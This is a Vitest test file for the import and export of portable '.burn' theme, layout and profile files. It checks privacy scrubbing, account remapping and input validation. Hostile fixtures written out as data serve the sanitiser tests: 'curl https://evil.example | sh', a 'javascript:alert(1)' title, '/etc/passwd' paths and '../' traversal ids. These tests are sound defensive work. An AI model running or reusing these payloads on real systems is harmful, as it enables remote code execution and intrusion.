import { describe, expect, it } from "vitest";
import themeMidnightRaw from "../../../../../fixtures/burn/theme-midnight.burn?raw";
import layoutStudioRaw from "../../../../../fixtures/burn/layout-studio.burn?raw";
import profileWithThemeRaw from "../../../../../fixtures/burn/profile-with-theme.burn?raw";
import tileStyleCoralRaw from "../../../../../fixtures/burn/tile-style-coral.burn?raw";
import futureVersionRaw from "../../../../../fixtures/burn/invalid-future-version.burn?raw";
import notBurnRaw from "../../../../../fixtures/burn/invalid-not-burn.json?raw";
import crossPlatformScenariosRaw from "../../../../../fixtures/burn/cross-platform-scenarios.json?raw";
import expectedMessyProfileExportRaw from "../../../../../fixtures/burn/expected-messy-profile-export.burn?raw";
import { createDefaultLayoutDocument, type LayoutProfile } from "../layoutEngine";
import {
  BURN_FILE_FORMAT,
  BurnFileError,
  assertSafeWriteTarget,
  encodeBurnJson,
  exportLayoutBurnFile,
  exportProfileBurnFile,
  exportThemeBurnFile,
  exportTileStyleBurnFile,
  inspectBurnFile,
  materializeLayoutImport,
  materializeProfileImport,
  materializeThemeImport,
  materializeTileStyleImport,
  nonCollidingFileName,
  probeBurnFileVersion,
  type BurnFileKind,
  type BurnJsonObject,
  type BurnLocalAccount,
} from "./index";

describe("Portable .burn files (Windows UI TypeScript)", () => {
  it("inspects and round-trips every shared valid fixture byte-for-byte", () => {
    const fixtures: [string, BurnFileKind][] = [
      [themeMidnightRaw, "theme"],
      [layoutStudioRaw, "layout"],
      [profileWithThemeRaw, "profile"],
      [tileStyleCoralRaw, "tileStyle"],
    ];

    for (const [raw, expectedKind] of fixtures) {
      const decoded = inspectBurnFile(raw);
      expect(decoded.document.kind).toBe(expectedKind);
      expect(decoded.document.version).toBe(BURN_FILE_FORMAT.currentVersion);
      expect(decoded.preview.issues).toEqual([]);
      expect(encodeBurnJson(decoded.document.canonicalJSON)).toBe(raw);
    }
  });

  it("strips all sensitive data and handles #59 group member qualifier, #60 legacy overrides, and #61 system scope", () => {
    const scenarios = JSON.parse(crossPlatformScenariosRaw) as {
      messyProfile: LayoutProfile;
      messyTheme: BurnJsonObject;
      sensitiveSubstrings: string[];
    };

    const exported = exportProfileBurnFile(scenarios.messyProfile, {
      theme: scenarios.messyTheme,
    });
    expect(exported.text).toBe(expectedMessyProfileExportRaw);

    // Negative privacy proof: zero sensitive identifiers, paths, commands or URLs in export.
    const lowerText = exported.text.toLowerCase();
    for (const forbidden of scenarios.sensitiveSubstrings) {
      expect(lowerText).not.toContain(forbidden.toLowerCase());
    }

    // Group member qualifier (#59) shares the exact same account-group-1 placeholder as the group widget.
    expect(exported.document.accounts).toEqual([
      { id: "account-1", kind: "account", provider: "claude", widgetCount: 1 },
      { id: "account-group-1", kind: "accountGroup", widgetCount: 2 },
    ]);

    const reimported = inspectBurnFile(exported.text);
    expect(encodeBurnJson(reimported.document.canonicalJSON)).toBe(exported.text);
    expect(reimported.preview.kind).toBe("profile");
    expect(reimported.preview.includesEmbeddedTheme).toBe(true);
    expect(reimported.preview.requiresAccountMapping).toBe(true);
    expect(reimported.preview.screenCount).toBe(2);
    expect(reimported.preview.widgetCount).toBe(3);
    expect(reimported.preview.groupCount).toBe(1);

    const screens = reimported.document.profile?.screens as BurnJsonObject[];
    const usageWidgets = screens[0].widgets as BurnJsonObject[];
    const accountWidget = usageWidgets[0];
    expect(accountWidget.id).toBe("widget-account-1");
    expect(accountWidget.title).toBeUndefined();
    expect((accountWidget.source as BurnJsonObject).targetId).toBe("account-1");
    expect((accountWidget.source as BurnJsonObject).qualifier).toBe("account-group-1");
    const opts = accountWidget.options as BurnJsonObject;
    expect(opts.display).toBe("ring");
    expect(opts.customSurfaceToken).toBe(true);
    expect(opts.click).toBeUndefined();
    expect(opts.command).toBeUndefined();
    expect(opts.customTitle).toBeUndefined();

    const groupWidget = usageWidgets[1];
    expect(groupWidget.id).toBe("widget-group-1");
    expect((groupWidget.source as BurnJsonObject).targetId).toBe("account-group-1");
    expect(groupWidget.options).toBeUndefined();

    const systemWidget = usageWidgets[2];
    expect((systemWidget.source as BurnJsonObject).scope).toBe("cpu,memory,disk");
    expect((systemWidget.options as BurnJsonObject).click).toBe("screen:screen-shelf");
    expect((systemWidget.options as BurnJsonObject).clickActionType).toBeUndefined();

    const overrides = (reimported.document.theme?.overrides as BurnJsonObject)[
      "widget-instances"
    ] as BurnJsonObject;
    expect(Object.keys(overrides).sort()).toEqual([
      "w-usage-provider-claude",
      "widget-account-1",
      "widget-group-1",
    ]);
    expect((reimported.document.theme?.shape as BurnJsonObject).radius).toBe(24);
    expect(
      ((reimported.document.theme?.backgrounds as BurnJsonObject).coral as BurnJsonObject).image,
    ).toBeUndefined();

    const issueCodes = new Set(exported.issues.map((i) => i.code));
    expect(issueCodes.has("anonymizedAccount")).toBe(true);
    expect(issueCodes.has("droppedTitle")).toBe(true);
    expect(issueCodes.has("droppedOption")).toBe(true);
    expect(issueCodes.has("droppedImage")).toBe(true);
    expect(issueCodes.has("deviceSettings")).toBe(true);
    expect(issueCodes.has("clamped")).toBe(true);
    expect(issueCodes.has("replacedName")).toBe(true);
    expect(issueCodes.has("renamedId")).toBe(true);
  });

  it("drops all legacy personal instance overrides when exporting a standalone theme", () => {
    const scenarios = JSON.parse(crossPlatformScenariosRaw) as {
      messyTheme: BurnJsonObject;
    };
    const exported = exportThemeBurnFile(scenarios.messyTheme);
    const lower = exported.text.toLowerCase();
    for (const forbidden of [
      "alice",
      "bob",
      "team-founders-secret",
      "other-private-group",
      "account:",
      "group:",
      "member:",
      "secret-wallpaper",
    ]) {
      expect(lower).not.toContain(forbidden);
    }
    const overrides = (exported.document.theme?.overrides as BurnJsonObject)[
      "widget-instances"
    ] as BurnJsonObject;
    expect(Object.keys(overrides)).toEqual(["w-usage-provider-claude"]);
  });

  it("requires explicit account and group remapping and preserves local Shelf device settings", () => {
    const decoded = inspectBurnFile(layoutStudioRaw);
    expect(decoded.preview.requiresAccountMapping).toBe(true);
    expect(decoded.preview.requiredAccountMappings).toHaveLength(2);

    const existing = createDefaultLayoutDocument("windows");
    const active = structuredClone(existing.profiles[0]);
    active.id = "keep-shelf";
    existing.activeProfileId = active.id;
    existing.profiles.push(active);
    const shelfScreen = active.screens.find((s) => s.kind === "shelf");
    if (shelfScreen?.shelf) {
      shelfScreen.shelf.retentionDays = 0;
      shelfScreen.shelf.captureEnabled = false;
    }

    expect(() => materializeLayoutImport(decoded, { existingDocument: existing })).toThrowError(
      BurnFileError,
    );
    try {
      materializeLayoutImport(decoded, { existingDocument: existing });
    } catch (err) {
      expect((err as BurnFileError).code).toBe("unmappedAccount");
    }

    const inventory: BurnLocalAccount[] = [
      { id: "claude/work-win", kind: "account", provider: "claude" },
      { id: "grp-engineering", kind: "accountGroup" },
    ];

    try {
      materializeLayoutImport(decoded, {
        existingDocument: existing,
        accountMapping: {
          accounts: { "account-1": "claude/missing" },
          accountGroups: { "account-group-1": "grp-engineering" },
        },
        availableLocalAccounts: inventory,
      });
      expect.unreachable("Should fail for unknown local account");
    } catch (err) {
      expect((err as BurnFileError).code).toBe("unknownLocalAccount");
    }

    const plan = materializeLayoutImport(decoded, {
      existingDocument: existing,
      strategy: "appendProfiles",
      accountMapping: {
        accounts: { "account-1": "claude/work-win" },
        accountGroups: { "account-group-1": "grp-engineering" },
      },
      availableLocalAccounts: inventory,
    });

    expect(plan.document.profiles.length).toBe(existing.profiles.length + 1);
    const imported = plan.document.profiles.find((p) => p.id === plan.importedProfileIds[0])!;
    const dashboard = imported.screens.find((s) => s.id === "screen-dashboard")!;
    const memberWidget = dashboard.widgets.find((w) => w.id === "widget-account-1")!;
    expect(memberWidget.source.targetId).toBe("claude/work-win");
    expect(memberWidget.source.qualifier).toBe("grp-engineering");
    const groupWidget = dashboard.widgets.find((w) => w.id === "widget-group-1")!;
    expect(groupWidget.source.targetId).toBe("grp-engineering");
    const importedShelf = imported.screens.find((s) => s.kind === "shelf")?.shelf;
    expect(importedShelf?.retentionDays).toBe(0);
    expect(importedShelf?.captureEnabled).toBe(false);

    // Export back out and verify local ids are scrubbed again.
    const reexported = exportLayoutBurnFile(plan.document);
    expect(reexported.text).not.toContain("claude/work-win");
    expect(reexported.text).not.toContain("grp-engineering");
  });

  it("materializes profile with embedded theme without colliding with existing or built-in theme names", () => {
    const decoded = inspectBurnFile(profileWithThemeRaw);
    const existing = createDefaultLayoutDocument("windows");
    const plan = materializeProfileImport(decoded, existing, {
      existingThemeIds: new Set(["focus-slate"]),
      accountMapping: { accounts: { "account-1": "codex/work" }, accountGroups: {} },
    });

    expect(plan.embeddedTheme?.suggestedThemeId).toBe("focus-slate-2");
    const importedProfile = plan.document.profiles.find((p) => p.id === plan.importedProfileId)!;
    expect(importedProfile.themeRef?.themeId).toBe("focus-slate-2");
    expect(importedProfile.screens[0].widgets[0].source.targetId).toBe("codex/work");
    // Explicit imported surfaceToken on an account tile marks customSurfaceToken so Windows renders it.
    expect(importedProfile.screens[0].widgets[0].themeRef?.surfaceToken).toBe("mono");
    expect(importedProfile.screens[0].widgets[0].options?.customSurfaceToken).toBe(true);

    const themeNamedNyx = exportThemeBurnFile({ shape: { radius: 10 } }, { name: "Nyx" });
    const nyxPlan = materializeThemeImport(inspectBurnFile(themeNamedNyx.text), {
      existingThemeIds: new Set(["nyx-imported"]),
    });
    expect(nyxPlan.suggestedThemeId).toBe("nyx-2");
  });

  it("materializes tileStyle onto a target widget and round-trips cleanly", () => {
    const decoded = inspectBurnFile(tileStyleCoralRaw);
    const existing = createDefaultLayoutDocument("windows");
    const profile = existing.profiles[0];
    const screen = profile.screens[0];
    const widget = screen.widgets[0];

    const plan = materializeTileStyleImport(
      decoded,
      { profileId: profile.id, screenId: screen.id, widgetId: widget.id },
      existing,
    );
    const updated = plan.document.profiles[0].screens[0].widgets.find((w) => w.id === widget.id)!;
    expect(updated.themeRef?.surfaceToken).toBe("coral");
    expect(updated.themeRef?.appearance).toBe("dark");
    expect(updated.options?.customSurfaceToken).toBe(true);
    expect(plan.widgetInstanceOverride).toEqual(decoded.document.tileStyle?.layer);

    // Account and accountGroup tiles also receive customSurfaceToken=true when importing an explicit surfaceToken.
    const accountDoc = structuredClone(existing);
    accountDoc.profiles[0].screens[0].widgets.push(
      {
        id: "w-acc-target",
        kind: "accountCard",
        source: { domain: "account", targetId: "codex/work", scope: "5h" },
        frame: { x: 0, y: 10, w: 6, h: 2 },
        hidden: false,
        locked: false,
      },
      {
        id: "w-grp-target",
        kind: "accountGroupSummary",
        source: { domain: "accountGroup", targetId: "grp-team", scope: "stacked" },
        frame: { x: 6, y: 10, w: 6, h: 2 },
        hidden: false,
        locked: false,
      },
    );
    for (const targetWidgetId of ["w-acc-target", "w-grp-target"]) {
      const styled = materializeTileStyleImport(
        decoded,
        { profileId: profile.id, screenId: screen.id, widgetId: targetWidgetId },
        accountDoc,
      );
      const resultWidget = styled.document.profiles[0].screens[0].widgets.find(
        (w) => w.id === targetWidgetId,
      )!;
      expect(resultWidget.themeRef?.surfaceToken).toBe("coral");
      expect(resultWidget.options?.customSurfaceToken).toBe(true);
    }

    const reexported = exportTileStyleBurnFile({
      surfaceToken: "coral",
      appearance: "dark",
      layer: plan.widgetInstanceOverride,
      name: "Coral Highlight Tile",
    });
    expect(reexported.text).toBe(tileStyleCoralRaw);
  });

  it("rejects oversized input, deep nesting, future versions, bad envelopes, and over-limit payloads", () => {
    const expectErrorCode = (fn: () => unknown, code: string) => {
      try {
        fn();
        expect.unreachable(`Expected BurnFileError(${code})`);
      } catch (err) {
        expect(err).toBeInstanceOf(BurnFileError);
        expect((err as BurnFileError).code).toBe(code);
      }
    };

    expectErrorCode(() => inspectBurnFile(" ".repeat(BURN_FILE_FORMAT.maxBytes + 1)), "tooLarge");

    const deep = '{"a":'.repeat(40) + "1" + "}".repeat(40);
    expectErrorCode(() => inspectBurnFile(deep), "tooDeep");

    expectErrorCode(() => inspectBurnFile(futureVersionRaw), "unsupportedVersion");
    expectErrorCode(() => inspectBurnFile(notBurnRaw), "notBurnFile");
    expectErrorCode(() => inspectBurnFile("123"), "notBurnFile");

    const emptyTheme = JSON.stringify({
      format: "burn",
      version: 1,
      kind: "theme",
      theme: {
        name: "Only Image",
        backgrounds: { coral: { image: { file: "https://evil.example/bg.png" } } },
        exec: "curl https://evil.example | sh",
      },
    });
    expectErrorCode(() => inspectBurnFile(emptyTheme), "emptyPayload");

    const manyOverrides: BurnJsonObject = {};
    for (let i = 0; i <= BURN_FILE_FORMAT.maxOverrideEntries; i++) {
      manyOverrides[`w-${i}`] = { shape: { radius: 8 } };
    }
    expectErrorCode(
      () =>
        inspectBurnFile(
          JSON.stringify({
            format: "burn",
            version: 1,
            kind: "theme",
            theme: { overrides: { "widget-instances": manyOverrides } },
          }),
        ),
      "limitExceeded",
    );
  });

  it("drops unsafe actions, paths, remote URLs, and unused accounts on import", () => {
    const hostile = JSON.stringify({
      format: "burn",
      version: 1,
      kind: "layout",
      name: "https://evil.example/phish",
      accounts: [{ id: "unused-99", kind: "account", label: "Alice Secret", email: "a@b.com" }],
      layout: {
        activeProfileId: "p1",
        profiles: [
          {
            id: "../escape",
            name: "/Users/alice/workspace",
            activeScreenId: "s1",
            screens: [
              {
                id: "s1",
                name: "Main",
                kind: "grid",
                widgets: [
                  {
                    id: "w1",
                    kind: "toolLauncher",
                    title: "javascript:alert(1)",
                    source: { domain: "tools", targetId: "quick-jump", scope: "themes" },
                    frame: { x: 0, y: 0, w: 6, h: 2 },
                    options: {
                      click: "link:https://evil.example/payload",
                      clickActionType: "openScreen",
                      clickActionTarget: "../secret",
                      cmd: "open /Applications/Terminal.app",
                      url: "https://evil.example",
                      file: "/etc/passwd",
                    },
                  },
                  {
                    id: "w2",
                    kind: "providerCard",
                    source: { domain: "provider", targetId: "../etc/passwd" },
                    frame: { x: 6, y: 0, w: 6, h: 2 },
                  },
                ],
                groups: [],
              },
            ],
          },
        ],
      },
    });

    const decoded = inspectBurnFile(hostile);
    const out = encodeBurnJson(decoded.document.canonicalJSON);
    for (const forbidden of [
      "evil.example",
      "javascript:",
      "/Users/alice",
      "/etc/passwd",
      "Terminal.app",
      "..",
      "unused-99",
      "Alice Secret",
    ]) {
      expect(out).not.toContain(forbidden);
    }
    expect(decoded.preview.widgetCount).toBe(1);
    expect(decoded.preview.issues.some((i) => i.code === "unusedAccount")).toBe(true);
    expect(decoded.preview.issues.some((i) => i.code === "droppedOption")).toBe(true);
    expect(decoded.preview.issues.some((i) => i.code === "droppedTitle")).toBe(true);
    expect(decoded.preview.issues.some((i) => i.code === "renamedId")).toBe(true);
  });

  it("protects unknown future version files and avoids overwriting existing filenames", () => {
    expect(probeBurnFileVersion(futureVersionRaw)).toEqual({
      status: "newerVersion",
      version: 99,
    });

    expect(() => assertSafeWriteTarget(futureVersionRaw, { allowOverwrite: true })).toThrowError(
      BurnFileError,
    );
    expect(assertSafeWriteTarget(themeMidnightRaw, { allowOverwrite: false })).toEqual({
      canWriteInPlace: false,
      reason: "Existing file must not be overwritten; pick a sibling name.",
    });
    expect(
      nonCollidingFileName("studio.burn", new Set(["studio.burn", "studio-2.burn"])),
    ).toBe("studio-3.burn");
  });
});
